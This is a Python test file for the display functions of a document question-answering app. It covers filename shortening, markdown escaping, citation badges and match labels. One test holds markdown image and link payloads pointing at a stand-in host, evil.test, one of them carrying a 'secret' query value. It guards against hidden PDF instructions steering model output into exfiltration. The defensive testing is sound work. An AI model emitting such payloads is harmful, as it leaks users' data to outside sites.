from voicerag.display import answer_markdown, escape_markdown, plural, shorten_middle


def test_short_names_untouched():
    assert shorten_middle("report.pdf", 30) == "report.pdf"


def test_long_name_keeps_extension_and_respects_limit():
    name = "a_very_long_report_name_for_the_annual_review_2024_final_v3.pdf"
    out = shorten_middle(name, 30)
    assert len(out) <= 30 and out.endswith(".pdf") and out.startswith("a_very") and "…" in out


def test_worst_case_names():
    assert len(shorten_middle("x" * 300 + ".pdf", 30)) <= 30
    assert len(shorten_middle("日本語の非常に長い文書名" * 10 + ".pdf", 30)) <= 30
    assert shorten_middle("noextension" * 10, 20).count("…") == 1
    assert shorten_middle(".pdf" * 20, 12)  # never empty or raising


def test_escape_markdown_makes_text_literal():
    assert escape_markdown("cost is $5 to $10 and *bold* #1 [x](y)") == (
        r"cost is \$5 to \$10 and \*bold\* \#1 \[x\](y)"
    )
    assert escape_markdown("plain words.") == "plain words."


def test_answer_markdown_only_neutralises_dollars():
    assert answer_markdown("**Bold** costs $5") == r"**Bold** costs \$5"


def test_plural():
    assert plural(1, "document") == "1 document" and plural(0, "document") == "0 documents"
    assert plural(2, "chunk") == "2 chunks"


def test_citation_markers_become_badges():
    from voicerag.display import answer_markdown

    assert answer_markdown("Uses 3 layers [1][2].") == "Uses 3 layers :blue-badge[1]:blue-badge[2]."
    assert answer_markdown("Both [1, 3].") == "Both :blue-badge[1, 3]."


def test_match_strength_bands():
    from voicerag.display import match_strength

    assert match_strength(0.74) == "Strong match"
    assert match_strength(0.58) == "Good match"
    assert match_strength(0.51) == "Weak match"


def test_match_color_follows_strength():
    from voicerag.display import match_color

    assert [match_color(s) for s in (0.8, 0.58, 0.51)] == ["green", "violet", "orange"]


def test_model_output_cannot_load_images_or_show_links():
    """A hidden instruction in a PDF must not make the browser contact another site."""
    for attack in (
        "![x](https://evil.test/?q=secret)",
        "![a [b] c](https://evil.test/i.png)",
        "[click](https://evil.test)",
        "![x][r]\n\n[r]: https://evil.test/i.png",
    ):
        shown = answer_markdown(attack)
        assert "](" not in shown and "]:" not in shown


def test_lines_of_bold_text_become_headings():
    assert answer_markdown("**What to do:**\nPay by May.\n\n**Dates**  \n- 1 May") == "### What to do\nPay by May.\n\n### Dates\n- 1 May"
    for text in ("**24 months**", "**Rent:** 672 pounds\nmore", "- **Rent**\n- **Repairs**\n"):  # an answer, a label, a list
        assert answer_markdown(text) == text
